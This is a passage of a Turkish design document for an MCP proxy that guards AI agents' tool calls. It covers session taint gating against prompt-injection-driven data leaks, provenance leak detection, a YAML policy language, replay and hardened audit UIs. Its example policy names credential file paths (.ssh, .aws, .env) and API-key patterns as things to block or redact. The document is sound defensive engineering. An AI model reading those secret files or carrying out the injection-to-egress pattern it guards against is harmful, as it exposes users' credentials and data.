clamp'ten kaçması (capability hedefi zaten çözülüyordu); boş
`rewrite_host` değerinin sessizce uygulanmaması.

**Komşu düzeltme (aynı denetimden, bu değişikliğe bağlı):**
`host_from_url` protokol-göreli (`//host/...`) girdide `https:////host`
üretip boş netlocla Capability doğrulamasını düşürüyordu — yeniden yazım
normalizasyonu bu yola dokunduğu için aynı `https:` önek kuralıyla
düzeltildi ve regresyon testine alındı.

**Reddedilen alternatifler:** kök dışı yolu sessizce köke yeniden yazmak
(aracı farklı bir dosyaya dokundurur — öngörülemez, denetim izi belirsiz);
approve kararını zeminden muaf tutmak (fail-open'i onay üzerinden yeniden
açar); şemasız URL'yi oldularak iletmek (kısıt kayıtlı ama uygulanmamış
kalırdı); uygulanmayan kısıtları yükleme zamanında reddetmek (DSL
alanlarını ölü bırakır — uygulama yerine yasak); `rewrite_host`'a şema
kısıtı (yalnız http/https — s3 vb. araç URL'lerini bilinçli olarak yeniden
yazar, politika `when` ile kapsamı zaten sınırlar).

**Bilinen sınırlar:** `RuleAction.rewrite_host` şemada min_length
taşımaz — boş değer zeminden reddedilir ama yüklemesinde geçer (şema
sıkılaştırması ayrı onay ister); geçersiz hedef dizgisi (ör. `::1`) bozuk
URL olarak İLETİLİR — araç hatası görünür şekilde patlar (fail-visible);
zemin kararı düştüğünde kısıt değeri karar olayından düşer, yalnız neden
dizgisinde kök taşınır (`hard:exec-allowlist` ile aynı şekil); kapanış
öncesi kaydedilmiş clamp'li oturumlar aynı politika altında GERÇEK fark
üretir — eski çalışma anı çağrıyı kısıtsız iletiyordu; determinizm
sözleşmesi aynı kod içindir.

---

## 7. Taint / bilgi akışı — zor çekirdek

Modelin içini göremiyoruz. Bu yüzden iki katmanlı bir yaklaşım:

### Katman A — IFC kapısı (sağlam, provenance'dan bağımsız)

Oturuma **güven etiketi** eklenir. Bir kez `untrusted_web` etiketi girdiyse, oturum "kirli" sayılır ve yüksek riskli yetenek sınıfları kısıtlanır:

- `secret.read` → deny
- `net.egress` (allowlist dışı) → approve
- `fs.write` (workspace dışı) → deny

Temizleme (declassification) yalnızca **kullanıcı onayıyla** veya oturum sonunda olur. Bu katman, taint'i tam bilemesek de lethal trifecta'yı keser.

**Bilinçli sıkılaştırma (örnek politika):** `readonly-research`, web taint sonrası allowlist'li host'ları da onay kapısına alır — güvenilmeyen içerik sonrası allowlist güveni sızıntı yüzeyi açar; düşük sürtünmeli `coding-agent` ile bu sıkı profil arasındaki ödünleşim benchmark tablosunda görünür (`benchmarks/asr.py`).

### Katman B — Provenance sezgisi (hassas, açıklanabilir)

Proxy, gördüğü her içerik parçasını (`context_inject`: tool sonucu, fetch edilen sayfa, dosya içeriği) etiketler. Giden tool argümanı bu parçalarla karşılaştırılır:

- Normalize + whitespace sadeleştirme + shingle (n=8 token) eşleşmesi.
- v2: embedding benzerliği (opsiyonel, `pgvector`).
- Eşleşme varsa `provenance` alanına `segment_id` yazılır; UI zinciri gösterir: **sayfa → tool sonucu → tool çağrısı → kural**.

**Dürüst sınır:** Katman B yanlış negatif verebilir (model içeriği yeniden yazarsa). README'de açıkça yazılır ve ölçülür (FP/FN tablosu). Katman A, B başarısız olduğunda hâlâ korur. Bu, mülakatta "farkındasın" sinyali veren türden bir tasarım kararı.

### 7.1 Karar kaydı — Katman B uygulaması: exact + shingle Overlap eşleştirici (2026-11-28)

**Karar:** `proxy/provenance.py` (saf, G/Ç'siz) uygulanır; `ProxyCore`
`tool_call` olayına `provenance` yazar. Segmentler yalnız proxy belleğinde
yaşar (`SegmentRegistry`: normalleştirilmiş içerik segment başına 64 KiB,
toplam 4 MiB — aşınca en eski düşer; olayda content_sha256 özeti kalır).
Eşleştirme iki sinyaldir, segment başına en güçlüsü taşınır:

1. **exact (çift yönlü):** çağrının normalleştirilmiş dizgi değerinden
   biri segmentin TAMAMINI içerir, veya değer segmentin içinde TAMAMEN
   geçer — her iki yönde iğne ≥ 12 karakter (işlev-sözcüğü gürültüsünü
   keser, tipik anahtar uzunluklarını yakalar). Kısa parola
   senaryolarında (8 token altı — shingle üretilemez) tek yakalama
   yoludur.
2. **shingle (Overlap katsayısı):** 8-token shingle kümelerinin
   `|∩| / min(|arg|, |segment|)` oranı ≥ 0.5 VE ≥ 2 ortak shingle.
   Overlap katsayısı bilinçli olarak kesirsel paydanın
   (`|∩|/|segment|`) yerine seçildi: uzun belgeden kısa paragraf
   sızdırıldığında kesirsel payda ateşlenmez (sızıntı segmentin küçük
   kesriyken bile arg'ın büyük kesmi segment malzemesidir — sızdırma
   dedektörü için doğru soru budur). ≥ 2 ortak shingle şartı kısa
   arg'larda tesadüfi çakışmayı dizginler.

Arg dizgileri shingle için TEK birleşik kümede toplanır (url + body gibi
bölünmüş sızıntı da yakalanır); shingle'lar blake2b 64-bit özet olarak
tutulur (yerleşik `hash()` süreç tohumludur — determinizm bozulurdu;
çıktı yalnız kardinalitelerden türetilir, küme yinelemesi çıktıya
sızamaz). Attack graph `sp` kenarları (mor, kısa kesikli, tooltip:
`exact` / `%NN shingle`) kaynak → çağrı nedenselliğini gösterir; aynı
kaynak-çağrı çiftine birden çok segment eşleşirse en güçlü sinyal taşınır.

**Gerekçe:** `Event.provenance`/`TaintRef` şemada hazırdı ama hiçbir kod
doldurmuyordu; attack graph'ın kaynak→çağrı kenarı verisizdi. Katman A
(oturum taint'i, politika, zeminler) DOKUNULMADI: provenance salt
denetim/görüntü verisidir — kararlar, replay paritesi ve ASR değişmez
(testle sabitlendi).

**Reddedilen alternatifler:** tam içeriği olaya yazmak (gizlilik
sözleşmesi ihlali — olayda yalnız özet yaşar); `pgvector`/embedding
(yeni bağımlılık; şemadaki `embedding` türü ileriye ayrılmış, asla
üretilmez); kesirsel payda (kısmi sızıntıyı kaçırır); her arg dizgisi
başına ayrı shingle kümesi (bölünmüş sızıntıyı kaçırır); yerleşik
`hash()` (süreç-tohumlu, determinizm ihlali).

**Bilinen sınırlar:** segment eşleşmesi ilk 64 KiB ile sınırlı (ötesi
düşer); KISA sızıntılarda (< ~16 token) ortadaki tek kelime değişikliği
tüm 8-gram'ları öldürebilir (n=8'in yapısı — birebir kopya exact'ten,
uzun sızıntı shingle'dan yakalanır, paraphrase dürüstçe kaçar); yeniden
yazılmış çevredeki kısa sır yakalanmaz (kısa sır tespiti redact_patterns
ve Katman A'nın alanıdır); kalıp metin (aynı sitenin alt bilgisi gibi)
≥ 2 ortak 8-gram taşıdığında shingle ateşlenebilir (FP — yalnız görüntü
verisi, tüm fetch çıktıları tek kaynak düğümüne birleştiğinden görsel
gürültü düşüktür); kayıt defteri belleği segment başına içerik + türetilmiş
shingle özetleridir (4 MiB içerik tavanına karşılık ölçülen ~55 MB
türetilmiş durum en kötü durumda — sınırlı ve belgelenmiştir).
**Süre bütçeleri (bağımsız denetim C1):** bütçeler bellek kadar karar
yolu süresini de sınırlar — çağrı başına ilk 256 dizgi, 32 KiB arg metni
ve 1024 exact yön-1 taraması (deterministik ilk-gelen-kesilir); bütçesiz
haliyle 43.000 dizgili tek çağrı dolu defterde 63 sn kilitliyordu,
bütçeli hali ~26 ms tavan. **Normalizasyon (denetim I1):** casefold tek
başına Türkçe 'İ' için asimetriktir ('i'+U+0307 üretir) — NFKD +
birleştirici sıyırma 'İ'/'i' ve NFC/NFD biçimlerini tutarlı indirger.
Ölçüm: dolu kayıt defterinde (64 × 64 KiB) sızıntı taşıyan çağrı kararla
p50 1.33 ms (Katman B'siz 0.048 ms; tam çevrim 0.217 ms) —
`benchmarks/latency.py` ikinci düzeyi.

---

## 8. Politika DSL

YAML, sürümlenmiş, deterministik, deny-overrides.

```yaml
version: 1
defaults:
  decision: deny
  approval_timeout: deny
  on_error: deny

rules:
  - id: fs-workspace-only
    when:
      capability: fs.read
      not: { path.within: "${workspace}" }
    then: deny
    reason: "Workspace dışı okuma"

  - id: secrets-guard
    when:
      any:
        - path.matches: "**/.ssh/**"
        - path.matches: "**/.aws/**"
        - path.matches: "**/.env"
    then: deny
    reason: "Kimlik bilgisi dosyası"

  - id: lethal-trifecta
    when:
      session.tainted_with: untrusted_web
      capability: net.egress
      not: { host.in: "${allowlist}" }
    then: approve
    reason: "Güvenilmeyen içerik sonrası dış ağ çağrısı"

  - id: shell-allowlist
    when:
      capability: proc.exec
      not: { command.in_allowlist: true }
    then: deny

  - id: redact-secrets
    when: { capability: fs.read }
    then: constrain
    action: redact_patterns: ["AKIA[0-9A-Z]{16}", "sk-[A-Za-z0-9]{20,}"]
```

Değerlendirme deterministik: yetkilendirme sırası `deny` > `approve` > `allow`; eşitlikte `rule_id` alfabetik. **`then: constrain` yetki vermez** — eşleşen kısıtları kazanan `allow`/`approve` kararına ekler. Bu ayrım, "çıktıdaki sırları redakte et" gibi yatay kuralların yetkilendirmeyi gölgelemesini engeller. `policy test` komutu, kaydedilmiş olay setine karşı politika değişikliklerinin farkını üretir.

---

## 9. Depolama ve replay

- **SQLite (WAL):** oturumlar, olaylar, manifestler, politikalar.
- **JSONL append-only log:** her satır `prev_hash` içerir (hash-chain). Kurcalama tespit edilebilir.
- **Replay:** `agentgate replay <session> --policy v2` → aynı olaylar yeni politikayla değerlendirilir; "eski politika allow, yeni politika deny" farkı tablo olarak çıkar.
- Replay, hem demo hem regresyon testi hem de `policy test` altyapısıdır.

---

## 10. UI (demo burada kazanılır)

Üç ekran yeter:

1. **Session Timeline:** solda ajan/araç olayları, sağda karar rozetleri; engellenen çağrı kırmızı, zinciri tıklanabilir.
2. **Attack Graph:** içerik kaynağı → ajan → tool → hedef düğümleri; engellenen kenar kesik çizgi.
3. **Policy Studio:** YAML editörü + kaydedilmiş oturum üzerinde anlık "şu an ne olurdu" önizlemesi.

V1'de yalnızca timeline gerekli; graf ikinci ay.

### 10.1 Karar kaydı — Session Timeline statik HTML üreticisi (2026-11-22)

**Karar:** `ui/timeline.py` kaydedilmiş oturumu kendi-kendine-yeten statik
HTML'e çevirir (`python -m ui.timeline <events.jsonl> [--out] [--title]`):
zincir `load_events` ile doğrulanır (bozuksa çıkış 2 — replay ile aynı
sözleşme, HTML üretilmez), `build_timeline_model` saf veriyle satırları,
`parent_id → parent_seq` zincir eşlemesini, karar/taint/onay
istatistiklerini ve onay görünümlerini üretir; render gömülü JSON +
vanilla JS ile istemcide çalışır (tür filtresi, satıra tıklayınca
nedensellik zinciri vurgusu). Harici kaynak yok — güvenlik aracı offline
çalışır. Katman: `ui/` salt görüntüleyicidir (`ui → core` +
`proxy.events`); iş mantığı içermez.

**Gerekçe:** timeline V3'ün son teslimatıdır (§12) ve demo'un merkezidir;
sıfır yeni bağımlılıkla (pydantic/pyyaml/jsonschema disiplini) tek
dosyalık offline çıktı üretir. Güvenilmeyen dizgiler (araç adı, hedef,
gerekçe) iki katmanda kaçışlanır: gömülü JSON'da `<`, `>` ve `&` unicode
kaçış gösterimine çevrilir (`</script>` blok kırılımı kapalı) ve DOM
yalnızca `textContent` ile kurulur (innerHTML yok) — XSS yüzeyi yok.
Model üreticisi render'dan ayrıktır: ileride tam UI ürünü (V5) aynı model
sözleşmesini tüketebilir.

**Reddedilen alternatifler:** React+TS SPA (§3'teki `agentgate-ui`
öngörüsü — node/npm toolchain, derleme hattı ve yeni üçüncü parti
bağımlılıklar ister; tek kullanıcılı yerel araç için 5a'da ağır; V5'in
tam UI ürününde bu sözleşme üzerine kurulabilir); FastAPI canlı oturum
sunucusu (§3 `agentgate-api` — timeline oturum sonrası incelemedir,
daemon + port + kimlik yüzeyi gerekmez). Attack graph ve Policy Studio
sonraki dilimler.

**Denetim düzeltmeleri (bağımsız denetim, 2026-11-22):** XSS iki katman
kaçışlaması zehirli oturumla deneysel olarak doğrulandı (ham `<` hiçbir
zaman HTML ayrıştırma anında yok; DOM salt textContent). Düzeltmeler:
(1) onay görünümünde payload'ın `seq`/`parent_seq`/`tool` anahtarları
yetkili alanları gölgeleyemez (payload süzülerek açılır); (2) şablon
yuvaları tek geçişte ikame edilir — güvenilmeyen session_id başka bir
yuvanın içeriğini çarpıştıramaz; (3) gömülü JSON yalnızca satırları
taşır (başlık/istatistik sunucu tarafında işlenmiş; ölü veri yok);
(4) `chain_ok` sıralı akış üzerinden hesaplanır; (5) yazma hatası
(olmayan dizin) anlaşılır iletiyle çıkış 2 verir. Bilinen sınır (önceki
fazlardan taşan): hash zinciri imza içermez — bütünlük sağlar, özgünlük
sağlamaz; ui bu yüzden tüm dizgileri güvenilmeyen muameleye tabi tutar.

### 10.2 Karar kaydı — Attack Graph statik SVG üreticisi (2026-11-26)

**Karar:** `ui/attack_graph.py` kaydedilmiş oturumu kendi-kendine-yeten
statik HTML'e (gömülü SVG) çevirir (`python -m ui.attack_graph
<events.jsonl> [--out] [--title]`): zincir `load_events` ile doğrulanır
(bozuksa çıkış 2 — replay/timeline sözleşmesi, HTML üretilmez),
`build_attack_graph_model` saf veriyle düğüm/kenarları üretir,
`layout_nodes` katmanlı deterministik yerleşimi hesaplar (kaynak | ajan |
çağrı | hedef; sabit nokta sabitleri, çağrılar seq sırasıyla), render
SVG'yi sunucu tarafında üretir; vanilla JS yalnızca vurgu/tooltip
etkileşimini taşır (textContent, innerHTML yok). Karar/onay atfı
`parent_id` üzerinden ilk-kayıt-yetkilidir (`proxy/replay.py` `setdefault`
paritesi: aynı parent'a ikinci karar/onay olayı ilkini ezmez). Approve
çözümlemesi fail-closed: yalnız kayıtlı onayın `outcome == "allow"`
literal'i "çağrı ulaştı" demektir — onay olayı yoksa veya sonuç başka
değerse kenar kesikli çizilir (-32001/-32002 gerçeği; `payload.outcome`
istemci-uydurabilir olduğu için literal denetimi zorunludur). Taint dürüst
gösterilir: ProxyCore taint'i oturum-düzeyi ve monoton tutar; çağrı-başına
taint anlık görüntüsü düğüm verisinde taşınır, kirlenmiş oturumda yapılan
çağrı düğümünde mor nokta çizilir. **Güncelleme (2026-11-28, Katman B):**
çağrı-başına `provenance` artık yazılıyor — Kaynak → çağrı nedenselliği
`sp` kenarlarıyla (mor, kısa kesikli; tooltip `exact` / `%NN shingle`)
çizilir; kaynak→ajan mor kenarı ve taint noktası yerinde kalır. Kaynak
düğümleri `(trust, source_ref)` çiftine göre birleşir; detail'inde ilk
enjeksiyonun olay sırası yazılıdır (zamansal nedensellik ipucu). Hedefler
`(kind, target)` çiftine göre birleşir. Kesikli kenar = "çağrı araca hiç
ulaşmadı" (§10 spesifikasyonu; kısa kesikli mor kenar = provenance akışı).
Determinizm: kümeler çıktıya `sorted()` ile girer (hash randomizasyonu
kapanışı); aynı olay listesi bayt-birebir aynı HTML'i üretir (testle
kanıtlı). Kaçışlama: SVG metin/attribute değerleri `html.escape(quote=True)`
ile (attribute'lar daima çift tırnak), gömülü JSON `\uXXXX` kaçışlarıyla,
token ikamesi tek geçişli; renk tek başına asla — kesikli çizgi + metin
rozet + efsane ikincil kodlamadır (karar paleti CVD'de kırmızı↔amber
ayrımında zayıftır).

**Gerekçe:** §10.2 spesifikasyonu ("içerik kaynağı → ajan → tool → hedef;
engellenen kenar kesik çizgi") timeline'ın (§10.1) model üreticisi /
render ayrımı üzerine birebir kurulur: sıfır yeni bağımlılık, offline,
JS kapalıyken bile graf görünür (SVG sunucu tarafında üretilir),
yerleşim/kesme/kaçışlama Python'da saf ve doğrudan test edilir
(determinizm testi HTML bayt-eşitliğidir).

**Reddedilen alternatifler:** (1) istemci-tarafı JS layout +
`createElementNS` — determinizm Python'da test edilemezdi, kaçışlama yüzeyi
çiftleşirdi; (2) Graphviz/d3/Mermaid — yeni üçüncü parti bağımlılık ya da
harici kaynak, offline değişmezi ihlali; (3) kaynak→her-kirlenmiş-çağrı
kenarları — olay günlüğü kanıtlamıyor (taint oturum-düzeyi), denetim
aracında veri uydurmaktır *(2026-11-28 güncellemesi: Katman B provenance'ı
yazdığından beri kaynak→çağrı kenarı artık kanıtlıdır — `sp` kenarı yalnız
gerçek eşleşme olduğunda çizilir)*; (4) çağrı sayısı tavanı — denetim
aracında düğüm gizlemek fail-open görüntüdür; (5) koyu mod — timeline
chrome ile parite önce gelir.

**Bilinen sınırlar:** çok çağrılı oturum (353 çağrılı benchmark oturumu)
uzun dikey sayfa üretir — veri gizlemek pahasına düzeltildi; hash zinciri
bütünlük sağlar, özgünlük sağlamaz (10.1'den taşan); `finding` olayları
proxy oturumlarında bulunmadığı için graf kapsamı dışıdır (inspector
bulguları manifestte zaten raporlanır).

---

### 10.3 Karar kaydı — Policy Studio yerel stdlib sunucusu (2026-11-27)

**Karar:** `ui/studio.py` kaydedilmiş oturum üzerinde anlık politika
önizlemesi çalıştırır (`python -m ui.studio <events.jsonl> [--policy YOL |
--manifest YOL] [--allowlist ...] [--workspace ...] [--port N]
[--no-browser]`): 127.0.0.1'de stdlib `ThreadingHTTPServer`; tarayıcıdaki
YAML editöründen her değişiklikte `POST /preview` gelir, sunucu taslağı saf
`evaluate_draft` çekirdeğiyle (`yaml.safe_load` → sözlük → `load_policy(dict)`
→ `replay(events, policy, shell_allowlist=...)`) yeniden değerlendirir ve
karar farkını `proxy.replay --json` alan sözleşmesiyle birebir aynı JSON
olarak döndürür. Başlangıç taslağı `--policy` dosyadan veya `--manifest`
üzerinden `inspector.suggest.render_policy_yaml` ile yüklenir (ikisi
birlikte verilemez); hiçbiri yoksa geçerli bir deny-all taslağı başlar.
Çıkış sözleşmesi kardeşleriyle aynı: 2 = yükleme hatası (bozuk zincir,
okunamayan girdi, çakışan bayraklar — sunucu başlamaz).

**Güvenlik tasarımı (yerel sunucu güvenlik aracına ağ yüzeyi açmaz):**
(1) `load_policy(str)` dizgiyi DOSYA YOLU sanır — editör metni asla dizgi
olarak geçmez, `yaml.safe_load` + `isinstance(dict)` + `load_policy(dict)`
borusu kullanılır; (2) gövde sınırı 1 MiB (413); (3) DNS rebinding: yalnız
127.0.0.1 bind + her istekte (GET dahil) `Host` doğrulaması — yeniden
bağlanan alan adı token'lı sayfayı okuyamaz; (4) CSRF/no-cors POST:
`Content-Type: application/json` zorunlu (415) + `X-Studio-Token` özel
başlığı (CORS ön-uçuşu da tetikler; sunucu CORS izni vermez) + token TEK
KULLANIMLIK (kilit altında rotasyon; token kapısını geçen yanıtlar yeni
token taşır, eskisi 403 — kapı öncesi reddedilen istekler token taşımaz);
(5) uç nokta kümesi kapalı (`/`, `/preview`), istekten dosya yolu asla
alınmaz, sunucu diske yazmaz — taslak kopyalaması istemci tarafında;
(6) XSS: başlangıç politikası gömülü JSON'da `\uXXXX` kaçışlarıyla, fark ve
hata dizgileri DOM'da yalnız `textContent` ile; sayfa CSP nonce'lu
(`default-src 'none'`), `nosniff`, `no-store`. Hatalar değer olarak
döner (`PreviewError`): hata iletisi kullanıcıya taşınır, sessiz izin yok.

**Gerekçe:** §10.3 spesifikasyonu ("YAML editörü + anlık önizleme") ancak
etkileşimli bir yerel sunucuyla karşılanır; replay ve suggest zaten saf ve
bellek-içi olduğundan HTTP kabuğu ince kalır ve tamamen test edilebilir
(`make_server` iş parçacığında koşar, kapılar http.client sondalarıyla
doğrulanır). "Aynı oturum + aynı politika = sıfır fark" değişmezi studio
üzerinden de testle sabitlenmiştir (Studio ⇄ `proxy.replay` paritesi).
Bilinçli bedel: timeline/attack-graph'ın "JS kapalıyken çalışır" özelliği
yoktur — bu araç tanımı gereği etkileşimlidir; çoklu sekme desteklenmez
(tek kullanımlık token ilk POST'ta döner, ikinci sekme 403 alır — tek
kullanıcılı yerel araç için kabul).

**Reddedilen alternatifler:** statik diff raporu (sıfır ağ yüzeyi ama
"anlık" yok — §10.3 karşılanmaz, kullanıcı tarafından reddedildi);
FastAPI/Flask (yeni üçüncü parti bağımlılık — bağımlılık disiplini ihlali);
oturum-başı sabit token (yakalanırsa süresiz yaşardı — tek kullanımlık
rotasyon seçildi); sayfa içi düzenlenebilir allowlist alanı (kayıt
paritesini bulanıklaştırır — CLI bayrağı + salt-okunur görüntü); canlı
proxy onay kuyruğu entegrasyonu (kapsamış şişer — Studio salt kaydedilmiş
oturum önizleyicisidir).

**Katman kuralı genişletmesi:** `ui/` görüntüleyici kuralı studio için
önizleyici-tüketici olarak genişletildi: `ui/studio.py` → `core` +
`proxy.events` + `proxy.replay` + `inspector.suggest` (kendi politika/karar
mantığı yoktur; kararı yalnız mevcut saf motorlar üretir). GEMINI.md §4
buna göre güncellendi.

---

## 11. Depo yapısı

```
agentgate/
├── core/           # şemalar (Pydantic, JSON şemayla birebir), policy
│                   # motoru, yol/host/komut normalizasyonu
├── proxy/          # MCP stdio köprüsü, karar + zeminler + kısıtlar,
│                   # taint, Katman B provenance (provenance.py),
│                   # hash-chain JSONL olay kaydı, replay
├── inspector/      # declared çıkarımı, probe'lar, sandbox arka uçları,
│                   # strace sensörü, diff → Manifest, politika taslağı
├── ui/             # timeline + attack_graph (statik HTML/SVG) + studio
│                   # (stdlib http.server) — sıfır üçüncü parti web bağımlılığı
├── benchmarks/     # gecikme/determinizm/ASR koşucuları + 10 sunuculuk
│                   # yerleşik ground-truth korpusu
├── docker/         # agentgate-sandbox imgesi (python:3.12-alpine + strace)
├── policies/       # örnek politikalar (JSON şemayla doğrulanır)
├── recordings/     # RecordingBackend için örnek davranış kayıtları
├── docs/           # veri modeli, şemalar, blog
└── tests/          # birim + sözleşme + adversarial + kapılı Docker
```

İlk gün taslağındaki `store/` (sqlite), `api/` (fastapi), `ui/` (react),
`cli/` (typer), `adapters/` (langchain) bilinçli olarak çıkarıldı —
değişmez #7 (sıfır üçüncü parti web bağımlılığı) önce geldi: olay kaydı
JSONL + hash-chain, taşıma stdio, UI sunucu tarafında üretilen statik
HTML. `events/` ve `manifests/` çalışma-zamanı çıktılarıdır (gitignored).

---

## 12. Yol haritası (haftada 10–15 saat)

| Hafta | Hedef | Bitti sayılır |
|---|---|---|
| 1–3 | **V1 — Proxy + allowlist** | stdio MCP proxy, YAML politika, audit log, `deny` çalışıyor, 2 dk demo |
| 4–6 | **V2 — Inspector** | Docker sandbox, fs/net/exec kaydı, declared⇄observed diff, rapor |
| 7–10 | **V3 — IFC + onay** | taint katmanı, lethal-trifecta, onay akışı, timeline UI |
| 11–14 | **V4 — Replay + ölçüm** | replay, `policy test`, 10 MCP sunucusu benchmark, latency tablosu — **tamamlandı** (PR #2 replay; `benchmarks/`: gecikme p50/p95, determinizm %100, ASR önce/sonra, 10 sunuculuk yerleşik ground-truth korpusu stdio+kapılı Docker) |
| 15–18 | **V5 — Cila** | attack graph, redaksiyon, README + blog + demo videosu — **tamamlandı** (PR #15 attack graph; #16 policy studio; #17 blog + non-goals; kapanış: #18 kısıt sözleşmesi zeminleri, #19 Katman B provenance; demo videosu kalır) |
| 19–24 | **Stretch** | eBPF sensör, gVisor, politika önerisi (manifest→policy), çoklu oturum |

Her aşamanın sonunda **çalışan bir demo** ve **bir metrik** var. Bu, 3. ayda "yarım sistem" hissini önler.

---

## 13. Metrikler (CV'ye giden sayılar)

- **Denetim:** 10 popüler MCP sunucusunda bildirilmemiş yetenek oranı; manuel doğrulanmış bulgu precision'ı.
- **Engelleme:** prompt injection korpusunda saldırı başarı oranı (ASR) önce/sonra; 100 temiz oturumda yanlış ret oranı.
- **Performans:** çağrı başına ek yük p50/p95; saniyedeki karar sayısı.
- **Replay:** 1000 olayda determinizm oranı (%100 hedef).
- **Kapsam:** desteklenen taşıma (stdio/HTTP) ve adaptör sayısı.

---

## 14. Riskler ve yapılmayacaklar

**Riskler:** sandbox kaçışı (gVisor + ayrı VM), taint yanlış negatifi (Katman A yedeği), MCP spesifikasyon değişimi (adaptör izolasyonu), kapsam kayması (her ay tek hedef).

**Non-goals:** malware analiz sandbox'ı değil; kurumsal DLP değil; model jailbreak savunması değil; host EDR değil. README'de bunlar yazılı olacak — olgunluk göstergesi.

**Etik/yetki:** yalnızca sahip olunan veya açık kaynak MCP sunucuları, izole ortamda. Üretim sistemine yönelik kullanım yok. Test kapsamı README'de.

---

## 15. Mülakat anlatısı (30 saniye)

> "Ajanların araç çağrılarını iki taraftan denetleyen bir katman yazdım. Çalıştırmadan önce, Docker sandbox'ta araç sunucusunu koşup gerçekte ne yaptığını syscall ve ağ düzeyinde kaydediyorum; tanıtımında yazanla karşılaştırıp manifest üretiyorum. Çalışma anında ise MCP proxy her çağrıyı kesiyor; içerik kaynağını izleyip politika uyguluyorum. 10 popüler MCP sunucusunun 6'sında bildirilmemiş yetenek buldum — Docker kesitinde 18 ekili davranışın tamamını, sıfır yanlış bulguyla yakaladım; injection korpusunda saldırı başarı oranını %100'den %20'ye düşürdüm, temiz oturumlarda yanlış ret %0, p50 karar ek yükü 0.048 ms / p95 0.068 ms, replay determinizmi %100."

Sayılar ölçümlerden gelir (README "Ölçüm / Benchmark" bölümü); cümle kalıbı hazır.
